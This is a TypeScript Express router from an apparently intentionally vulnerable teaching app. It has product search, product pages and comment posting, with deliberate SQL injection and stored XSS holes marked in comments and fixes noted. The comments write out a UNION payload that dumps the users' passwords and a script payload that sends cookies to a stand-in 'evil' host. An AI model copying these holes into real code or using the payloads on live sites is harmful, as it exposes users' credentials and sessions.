import { Router } from "express";
import { db } from "../db/index.js";
import { page } from "../views.js";

export const productsRouter = Router();

// VULNERABLE (intentional): SQL Injection via LIKE clause, CWE-89.
// Exploit: q = x' UNION SELECT username, password, 1 FROM users --
// leaks the users table through a "product search" box.
//
// Fix: db.prepare("SELECT * FROM products WHERE name LIKE ?").all(`%${q}%`)
// See SECURITY.md #1.
productsRouter.get("/search", (req, res) => {
  const q = String(req.query.q ?? "");
  const rows = q
    ? (db
        .prepare(`SELECT * FROM products WHERE name LIKE '%${q}%'`)
        .all() as { id: number; name: string; price: number }[])
    : (db.prepare("SELECT * FROM products").all() as {
        id: number;
        name: string;
        price: number;
      }[]);

  const list = rows
    .map((r) => `<li><a href="/products/${r.id}">${r.name}</a> — $${r.price}</li>`)
    .join("");

  res.send(
    page(
      "Search",
      `<h1>Product search</h1>
       <form method="get" action="/search">
         <input name="q" placeholder="search products" value="${q}">
         <button type="submit">Search</button>
       </form>
       <ul>${list}</ul>`
    )
  );
});

productsRouter.get("/products/:id", (req, res) => {
  const id = Number(req.params.id);
  const product = db.prepare("SELECT * FROM products WHERE id = ?").get(id) as
    | { id: number; name: string; price: number }
    | undefined;

  if (!product) return res.status(404).send(page("Not found", "<p>No such product.</p>"));

  const comments = db
    .prepare("SELECT * FROM comments WHERE product_id = ?")
    .all(id) as { author: string; text: string }[];

  // VULNERABLE (intentional): Stored XSS, CWE-79.
  // Comment author/text are dropped straight into the HTML response with
  // no escaping, so a comment like <script>document.location='//evil?c='+document.cookie</script>
  // runs in every visitor's browser and can steal the (already-insecure)
  // session cookie set in auth.ts.
  //
  // Fix: escape user content before interpolating into HTML (e.g. a
  // small escapeHtml() helper, or a templating engine that auto-escapes
  // like EJS/Pug by default). See SECURITY.md #2.
  const commentsHtml = comments
    .map((c) => `<li><b>${c.author}</b>: ${c.text}</li>`)
    .join("");

  res.send(
    page(
      product.name,
      `<h1>${product.name} — $${product.price}</h1>
       <h2>Comments</h2>
       <ul>${commentsHtml}</ul>
       <form method="post" action="/products/${id}/comments">
         <input name="author" placeholder="your name"><br>
         <textarea name="text" placeholder="comment"></textarea><br>
         <button type="submit">Post comment</button>
       </form>`
    )
  );
});

productsRouter.post("/products/:id/comments", (req, res) => {
  const id = Number(req.params.id);
  const { author, text } = req.body as { author?: string; text?: string };

  db.prepare(
    "INSERT INTO comments (product_id, author, text) VALUES (?, ?, ?)"
  ).run(id, author ?? "anonymous", text ?? "");

  res.redirect(`/products/${id}`);
});
